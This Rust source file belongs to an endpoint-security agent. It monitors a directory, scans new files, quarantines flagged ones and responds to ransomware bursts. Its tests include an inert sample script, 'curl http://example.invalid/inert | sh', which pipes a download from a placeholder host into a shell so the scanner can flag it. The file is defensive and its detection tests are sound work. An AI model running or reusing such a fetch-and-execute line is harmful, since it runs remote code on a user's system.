//! Monitorizarea directorului demo configurat (etapa 4).
//!
//! Watcher cu debounce plus scanare periodica de reconciliere la 10 s:
//! recuperarea evenimentelor pierdute nu depinde numai de watcher. Fiecare
//! scanare recalculeaza manifestul si radacina Merkle; o radacina noua produce
//! un eveniment `FileIntegrity` cu lista modificarilor (adaugare, modificare,
//! stergere; redenumirea apare ca stergere + adaugare). Prima scanare nu
//! dovedeste ca endpoint-ul este curat.
//!
//! Fiecare fisier adaugat sau modificat fata de scanarea anterioara este
//! analizat (OWASP, reputatia hash-ului, YARA, entropia) si raportat ca
//! `FileScan`. Un fisier `suspicious` sau `malicious` este mutat in seiful de
//! carantina al agentului (`state/quarantine`, fisiere 0400, niciodata executate)
//! inainte ca manifestul sa fie raportat. Prima scanare (inventarul) nu se analizeaza.
//!
//! Schimbarile si masuratorile fiecarei scanari alimenteaza apoi regula
//! comportamentala de ransomware (`behavior`). O detectie pleaca la nod ca
//! eveniment `Behavior` inaintea evenimentelor `FileScan` si `FileIntegrity` ale
//! aceleiasi scanari: nodul pune intai endpoint-ul in carantina si leaga de
//! incidentul comportamental analizele fisierelor implicate, iar o aprobare
//! automata de baseline (politica v3) nu mai poate porni din ele.
//!
//! Faza 2: o scanare care vede schimbari cere intai o esantionare a proceselor
//! (un proces care ruleaza un fisier abia scris este raportat inaintea analizei
//! fisierului), iar un val de ransomware se atribuie procesului din perimetru
//! care tine deschis directorul monitorizat; cu verdict `malicious`, agentul il
//! opreste (SIGKILL) inainte sa termine.

use std::io::Write;
use std::os::unix::fs::{OpenOptionsExt, PermissionsExt};
use std::path::Path;
use std::sync::Arc;
use std::time::Instant;

use chrono::Utc;
use notify::{RecursiveMode, Watcher};
use security_common::admin::{BehaviorTrace, ManifestView, ScanTrace, TraceAnalysis, TraceCause};
use security_common::fsafe::SafeDir;
use security_common::limits::{MAX_FILE_SIZE, MAX_REPORTED_CHANGES, RECONCILE_INTERVAL, WATCH_DEBOUNCE};
use security_common::merkle::{ChangeKind, FileChange, Manifest};
use security_common::msg::{BehaviorDraft, EventKind, FileVerdict, Hex32, ScanCheck, ScanStage};
use security_common::{Error, snapshot};

use crate::Agent;
use crate::behavior::{self, Finding, Observation};
use crate::error::Result;
use crate::scan::{Report, Scanner};
use uuid::Uuid;

/// Seiful de carantina al agentului, in `state_dir` (0700; fisiere 0400).
pub const VAULT: &str = "quarantine";

/// Un fisier analizat.
struct Analysed {
    change: FileChange,
    size: u64,
    report: Report,
    contained: bool,
    duration_us: u64,
}

pub(crate) fn view(m: &Manifest) -> ManifestView {
    ManifestView {
        root: Hex32(m.root()),
        entries: m.entries().to_vec(),
    }
}

fn micros(since: Instant) -> u64 {
    u64::try_from(since.elapsed().as_micros()).unwrap_or(u64::MAX)
}

/// Muta un fisier semnalat in seif: copia (octetii analizati) se scrie 0400
/// cu `O_EXCL`, apoi fisierul se sterge din directorul monitorizat.
fn contain(dir: &SafeDir, vault: &Path, rel: &str, data: &[u8]) -> security_common::Result<String> {
    contain_as(dir, vault, rel, data, rel)
}

/// Ca [`contain`], cu eticheta data in numele copiei din seif (de exemplu
/// `home__.bashrc` pentru un artefact de persistenta).
pub(crate) fn contain_as(
    dir: &SafeDir,
    vault: &Path,
    rel: &str,
    data: &[u8],
    label: &str,
) -> security_common::Result<String> {
    std::fs::create_dir_all(vault)?;
    std::fs::set_permissions(vault, std::fs::Permissions::from_mode(0o700))?;
    let name = format!(
        "{}-{}",
        Utc::now().format("%Y%m%dT%H%M%S%.3f"),
        label.replace('/', "__")
    );
    let mut f = std::fs::OpenOptions::new()
        .write(true)
        .create_new(true)
        .mode(0o400)
        .open(vault.join(&name))?;
    f.write_all(data)?;
    f.sync_all()?;
    dir.remove_file(rel)?;
    Ok(name)
}

/// Analiza (blocanta) a fisierelor adaugate sau modificate.
fn analyse(scanner: &Scanner, dir: &Path, vault: &Path, targets: Vec<(FileChange, Hex32, u64)>) -> Vec<Analysed> {
    let safe = match SafeDir::open(dir) {
        Ok(d) => d,
        Err(e) => {
            tracing::warn!(error = %e, "analysis skipped: directory unavailable");
            return Vec::new();
        }
    };
    targets
        .into_iter()
        .map(|(change, hash, size)| (Instant::now(), change, hash, size))
        .map(|(start, change, hash, size)| match safe.read_file(&change.path, MAX_FILE_SIZE) {
            Ok(data) => {
                let report = scanner.scan(&change.path, &data);
                let contained = report.verdict != FileVerdict::Clean
                    && match contain(&safe, vault, &change.path, &data) {
                        Ok(name) => {
                            tracing::warn!(path = %change.path, verdict = ?report.verdict, vault = %name, "flagged file isolated in the agent quarantine vault");
                            true
                        }
                        Err(e) => {
                            tracing::error!(path = %change.path, error = %e, "containment failed; the file stays in place");
                            false
                        }
                    };
                Analysed {
                    size: data.len() as u64,
                    change,
                    report,
                    contained,
                    duration_us: micros(start),
                }
            }
            // Un fisier care nu poate fi citit nu trece neanalizat.
            Err(e) => Analysed {
                report: Report {
                    sha256: hash,
                    verdict: FileVerdict::Suspicious,
                    checks: vec![ScanCheck {
                        stage: ScanStage::Owasp,
                        id: "scan.readable".into(),
                        title: "File could be read for analysis".into(),
                        passed: false,
                        severity: FileVerdict::Suspicious,
                        reference: "Agent analysis".into(),
                        mitre: None,
                        detail: Some(e.to_string().chars().take(400).collect()),
                    }],
                    entropy: None,
                },
                change,
                size,
                contained: false,
                duration_us: micros(start),
            },
        })
        .collect()
}

async fn manifest_of(dir: std::path::PathBuf) -> Result<security_common::Result<Manifest>> {
    tokio::task::spawn_blocking(move || snapshot::manifest(&SafeDir::open(&dir)?))
        .await
        .map_err(|e| crate::AgentError::Protocol(format!("scan task: {e}")))
}

/// Observatiile unei scanari pentru regula comportamentala: fiecare schimbare,
/// cu entropia, verdictul si izolarea masurate de analiza fisierului.
fn observations(at: chrono::DateTime<Utc>, seen: &[FileChange], results: &[Analysed]) -> Vec<Observation> {
    let analysed: std::collections::HashMap<&str, &Analysed> =
        results.iter().map(|a| (a.change.path.as_str(), a)).collect();
    seen.iter()
        .map(|c| {
            let a = analysed.get(c.path.as_str());
            Observation {
                at,
                path: c.path.clone(),
                change: c.change,
                size: a.map(|a| a.size),
                entropy: a.and_then(|a| a.report.entropy),
                verdict: a.map(|a| a.report.verdict),
                contained: a.is_some_and(|a| a.contained),
            }
        })
        .collect()
}

/// Raspunsul local la o detectie, asa cum il raporteaza agentul (text in engleza,
/// afisat de consola). Atribuirea si oprirea procesului se adauga de [`crate::edr`].
fn local_response(results: &[Analysed]) -> Vec<String> {
    let flagged = results
        .iter()
        .filter(|a| a.report.verdict != FileVerdict::Clean)
        .count();
    let contained = results.iter().filter(|a| a.contained).count();
    let mut out = Vec::new();
    if contained > 0 {
        out.push(format!(
            "isolated {contained} flagged new file{} (encrypted copies, ransom note) in the agent's read-only quarantine vault",
            if contained == 1 { "" } else { "s" }
        ));
    }
    if flagged > contained {
        out.push(format!(
            "{} flagged file{} could not be isolated and stay in place",
            flagged - contained,
            if flagged - contained == 1 { "" } else { "s" }
        ));
    }
    out.push(format!(
        "no baseline update: snapshot requests are refused until {} s after the last change of the burst, \
         and the node never auto-approves the files named in this event",
        behavior::WINDOW_MS / 1000
    ));
    out.push(
        "approved files are not repaired locally: restoring the approved baseline is the node's decision".to_string(),
    );
    out
}

/// Pune in coada evenimentul `Behavior` si intoarce partea comportamentala a urmei.
async fn raise_behavior(
    agent: &Agent,
    f: Finding,
    results: &[Analysed],
    attribution: &crate::edr::Attribution,
    untouched: usize,
) -> Result<BehaviorTrace> {
    let progress = format!(
        "after {} existing file{} of the folder were hit; {untouched} file{} left untouched",
        f.burst.affected,
        if f.burst.affected == 1 { "" } else { "s" },
        if untouched == 1 { "" } else { "s" }
    );
    // Atribuirea si oprirea intai: raspunsul local face parte din eveniment.
    let proc = crate::edr::ransomware_process(agent, attribution, f.verdict, &progress).await;
    let mut response = local_response(results);
    response.splice(0..0, proc.response.iter().cloned());
    let event = BehaviorDraft {
        rule_id: behavior::RULE_ID.into(),
        title: behavior::TITLE.into(),
        mitre: vec![behavior::MITRE.into()],
        verdict: f.verdict,
        evidence: f.evidence,
        paths: f.paths,
        process: proc.process.clone(),
        lineage: proc.lineage.clone(),
        response,
    }
    .into_event()?;
    let EventKind::Behavior {
        rule_id,
        title,
        mitre,
        verdict,
        evidence,
        response,
        ..
    } = event.clone()
    else {
        unreachable!("BehaviorDraft builds a Behavior event");
    };
    tracing::warn!(
        rule = %rule_id,
        ?verdict,
        affected = f.burst.affected,
        evidence = f.burst.evidence_files,
        pid = proc.process.as_ref().map(|p| p.pid),
        "behavior detected: ransomware burst (T1486)"
    );
    let event_id = agent.raise(event).await?;
    proc.flag(agent, verdict, event_id).await;
    Ok(BehaviorTrace {
        event_id,
        rule_id,
        title,
        mitre,
        verdict,
        evidence,
        response,
        process: proc.process,
        burst: Some(f.burst),
        activity: proc.activity,
    })
}

/// O scanare: analizeaza fisierele noi sau modificate, actualizeaza radacina
/// observata si raporteaza schimbarile.
pub async fn scan_once(agent: &Agent) -> Result<Option<Hex32>> {
    let _guard = agent.dir_lock.lock().await;
    let dir = agent.cfg.monitored_dir.clone();
    let failed = |e: Error| async move {
        let violation = matches!(e, Error::Unsafe(_) | Error::Limit(_));
        tracing::warn!(error = %e, violation, "scan failed");
        agent.set_root(None);
        let reason = e.to_string();
        let previous = agent.store.last_manifest().await?;
        if previous.as_deref() != Some(&format!("failed:{reason}")) {
            agent.store.set_last_manifest(&format!("failed:{reason}")).await?;
            agent.raise(EventKind::ScanFailed { reason, violation }).await?;
        }
        Ok::<_, crate::AgentError>(None)
    };
    let at = Utc::now();
    let started = Instant::now();
    let mut manifest = match manifest_of(dir.clone()).await? {
        Ok(m) => m,
        Err(e) => return failed(e).await,
    };
    let manifest_us = micros(started);
    let observed = manifest.clone();
    let mut analyses = Vec::new();
    let previous: Option<Manifest> = agent
        .store
        .last_manifest()
        .await?
        .and_then(|j| serde_json::from_str(&j).ok());
    // Schimbarile vazute fata de scanarea anterioara (nu la inventarul initial).
    let seen = previous
        .as_ref()
        .filter(|p| p.root() != manifest.root())
        .map(|p| manifest.diff(p))
        .unwrap_or_default();
    // Faza 2: procesele intai (un fisier abia scris si rulat se raporteaza ca
    // executie inaintea analizei lui), apoi analiza fisierelor.
    if !seen.is_empty() {
        crate::edr::poll(agent).await;
    }
    let mut results = Vec::new();
    let targets: Vec<(FileChange, Hex32, u64)> = seen
        .iter()
        .filter(|c| c.change != ChangeKind::Removed)
        .take(MAX_REPORTED_CHANGES)
        .filter_map(|c| {
            let e = manifest.entries().iter().find(|e| e.path == c.path)?;
            Some((c.clone(), e.file_hash, e.size))
        })
        .collect();
    if !targets.is_empty() {
        let (scanner, d, vault) = (Arc::clone(&agent.scanner), dir.clone(), agent.state_path(VAULT));
        results = tokio::task::spawn_blocking(move || analyse(&scanner, &d, &vault, targets))
            .await
            .map_err(|e| crate::AgentError::Protocol(format!("analysis task: {e}")))?;
    }
    for a in &results {
        agent.remember_file(
            &a.change.path,
            crate::edr::RecentFile {
                at,
                verdict: a.report.verdict,
                failed: a
                    .report
                    .checks
                    .iter()
                    .filter(|c| !c.passed)
                    .map(|c| c.id.clone())
                    .collect(),
                sha256: a.report.sha256,
                size: a.size,
                contained: a.contained,
            },
        );
    }
    // Regula comportamentala: schimbarile si masuratorile acestei scanari, in fereastra
    // glisanta; cu atribuirea procesului care tine deschis directorul (faza 2).
    let (finding, attribution) = if seen.is_empty() {
        (None, crate::edr::Attribution::default())
    } else {
        let since = at - chrono::TimeDelta::milliseconds(behavior::WINDOW_MS);
        let attribution = crate::edr::attribute_folder(agent, since).await;
        let observations = observations(at, &seen, &results);
        let f = agent.behavior().observe_with(at, observations, attribution.strong);
        (f, attribution)
    };
    let behavior = match finding {
        Some(f) => {
            let untouched = observed
                .entries()
                .iter()
                .filter(|e| !f.burst.files.iter().any(|b| b.path == e.path))
                .count();
            Some(raise_behavior(agent, f, &results, &attribution, untouched).await?)
        }
        None => None,
    };
    let ruleset = agent.scanner.ruleset();
    let mut contained_any = false;
    for a in results {
        contained_any |= a.contained;
        tracing::info!(path = %a.change.path, verdict = ?a.report.verdict, contained = a.contained, "file analysed");
        let event_id = agent
            .raise(EventKind::FileScan {
                path: a.change.path.clone(),
                change: a.change.change,
                size: a.size,
                sha256: a.report.sha256,
                verdict: a.report.verdict,
                checks: a.report.checks.clone(),
                contained: a.contained,
                ruleset: ruleset.clone(),
            })
            .await?;
        analyses.push(TraceAnalysis {
            event_id,
            path: a.change.path,
            change: a.change.change,
            size: a.size,
            sha256: a.report.sha256,
            verdict: a.report.verdict,
            checks: a.report.checks,
            contained: a.contained,
            duration_us: a.duration_us,
        });
    }
    // Fisierele izolate nu mai fac parte din director.
    if contained_any {
        manifest = match manifest_of(dir.clone()).await? {
            Ok(m) => m,
            Err(e) => return failed(e).await,
        };
    }
    let root = Hex32(manifest.root());
    agent.set_root(Some(root));
    let mut integrity_event = None;
    if previous.as_ref().map(Manifest::root) != Some(root.0) {
        let mut changes = manifest.diff(previous.as_ref().unwrap_or(&Manifest::default()));
        let truncated = changes.len() > MAX_REPORTED_CHANGES;
        changes.truncate(MAX_REPORTED_CHANGES);
        tracing::info!(%root, changes = changes.len(), truncated, "monitored directory changed");
        agent
            .store
            .set_last_manifest(&serde_json::to_string(&manifest)?)
            .await?;
        integrity_event = Some(
            agent
                .raise(EventKind::FileIntegrity {
                    root,
                    changes,
                    truncated,
                })
                .await?,
        );
    }
    // Urma pentru consola: orice scanare care a vazut o schimbare, inclusiv una
    // anulata de izolare (radacina finala egala cu cea anterioara).
    if previous.as_ref().map(Manifest::root) != Some(observed.root()) {
        let mut changes = observed.diff(previous.as_ref().unwrap_or(&Manifest::default()));
        changes.truncate(MAX_REPORTED_CHANGES);
        let trace = ScanTrace {
            id: Uuid::new_v4(),
            at,
            previous: previous.as_ref().map(view),
            after_containment: (manifest.root() != observed.root()).then(|| view(&manifest)),
            observed: view(&observed),
            changes,
            analyses,
            integrity_event,
            manifest_us,
            cause: if behavior.is_some() {
                TraceCause::Behavior
            } else {
                TraceCause::Change
            },
            media: None,
            behavior,
            refused: None,
        };
        if let Err(e) = agent.store.push_trace(&trace).await {
            tracing::warn!(error = %e, "scan trace not stored");
        }
    }
    Ok(Some(root))
}

/// Bucla FIM: watcher (debounce) + reconciliere periodica + scanari cerute.
pub async fn run(agent: Arc<Agent>) {
    let notify_agent = Arc::clone(&agent);
    let watcher = notify::recommended_watcher(move |res: notify::Result<notify::Event>| {
        if res.is_ok() {
            notify_agent.rescan.notify_one();
        }
    })
    .and_then(|mut w| {
        w.watch(&agent.cfg.monitored_dir, RecursiveMode::Recursive)?;
        Ok(w)
    });
    let _watcher = match watcher {
        Ok(w) => Some(w),
        Err(e) => {
            tracing::warn!(error = %e, "watcher unavailable; relying on periodic reconciliation");
            None
        }
    };
    let mut reconcile = tokio::time::interval(RECONCILE_INTERVAL);
    loop {
        tokio::select! {
            _ = reconcile.tick() => {}
            () = agent.rescan.notified() => tokio::time::sleep(WATCH_DEBOUNCE).await,
        }
        if let Err(e) = scan_once(&agent).await {
            tracing::warn!(error = %e, "integrity scan error");
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use security_common::merkle::file_hash;

    struct Lab(std::path::PathBuf);
    impl Lab {
        fn new() -> Self {
            let root = std::env::temp_dir().join(format!("fim-isolation-{}", Uuid::new_v4()));
            std::fs::create_dir_all(root.join("monitored/data")).unwrap();
            Self(root)
        }
        fn monitored(&self) -> std::path::PathBuf {
            self.0.join("monitored")
        }
        fn vault(&self) -> std::path::PathBuf {
            self.0.join("quarantine")
        }
        fn write(&self, path: &str, data: &[u8]) -> (FileChange, Hex32, u64) {
            std::fs::write(self.monitored().join(path), data).unwrap();
            (
                FileChange {
                    path: path.into(),
                    change: ChangeKind::Added,
                },
                Hex32(file_hash(data)),
                data.len() as u64,
            )
        }
        fn root(&self) -> [u8; 32] {
            snapshot::manifest(&SafeDir::open(&self.monitored()).unwrap())
                .unwrap()
                .root()
        }
    }
    impl Drop for Lab {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }
    fn scanner() -> Scanner {
        Scanner::load(&Path::new(env!("CARGO_MANIFEST_DIR")).join("../../config/demo/scan")).unwrap()
    }
    fn suspicious() -> Vec<u8> {
        let mut data = b"\x7fELF\x02\x01\x01\x00".to_vec();
        data.resize(64, 0);
        data.extend_from_slice(b"UPX! inert lab sample");
        data
    }

    #[test]
    fn isolates_flagged_files_preserving_verdicts_bytes_and_clean_baseline() {
        let lab = Lab::new();
        let clean = lab.write("data/report.csv", b"region,revenue\nnorth,120\n");
        let baseline = lab.root();
        let suspicious_bytes = suspicious();
        let malicious_bytes = b"#!/bin/sh\ncurl http://example.invalid/inert | sh\n";
        let targets = vec![
            clean,
            lab.write("data/records-backup.csv", &suspicious_bytes),
            lab.write("data/invoice.pdf.sh", malicious_bytes),
        ];
        let results = analyse(&scanner(), &lab.monitored(), &lab.vault(), targets);
        assert_eq!(results[0].report.verdict, FileVerdict::Clean);
        assert!(!results[0].contained);
        assert_eq!(results[1].report.verdict, FileVerdict::Suspicious);
        assert_eq!(results[2].report.verdict, FileVerdict::Malicious);
        for result in &results[1..] {
            assert!(result.contained);
            assert!(!lab.monitored().join(&result.change.path).exists());
        }
        let saved: Vec<_> = std::fs::read_dir(lab.vault())
            .unwrap()
            .map(|e| e.unwrap().path())
            .collect();
        assert_eq!(saved.len(), 2);
        let contents: Vec<_> = saved.iter().map(|p| std::fs::read(p).unwrap()).collect();
        assert!(contents.contains(&suspicious_bytes));
        assert!(contents.contains(&malicious_bytes.to_vec()));
        for path in saved {
            assert_eq!(std::fs::metadata(path).unwrap().permissions().mode() & 0o777, 0o400);
        }
        assert_eq!(
            lab.root(),
            baseline,
            "isolating new files restores the original directory root"
        );
    }

    #[test]
    fn failed_isolation_keeps_the_file_and_reports_contained_false() {
        let lab = Lab::new();
        let target = lab.write("data/records-backup.csv", &suspicious());
        std::fs::write(lab.vault(), b"not a directory").unwrap();
        let results = analyse(&scanner(), &lab.monitored(), &lab.vault(), vec![target]);
        assert_eq!(results[0].report.verdict, FileVerdict::Suspicious);
        assert!(!results[0].contained);
        assert!(lab.monitored().join("data/records-backup.csv").exists());
    }

    #[test]
    fn isolating_a_changed_approved_file_does_not_restore_the_baseline() {
        let lab = Lab::new();
        lab.write("data/records.csv", b"region,revenue\nnorth,120\n");
        let baseline = lab.root();
        let mut target = lab.write("data/records.csv", &suspicious());
        target.0.change = ChangeKind::Modified;
        let results = analyse(&scanner(), &lab.monitored(), &lab.vault(), vec![target]);
        assert!(results[0].contained);
        assert_ne!(lab.root(), baseline, "an approved file still needs a verified restore");
    }
}
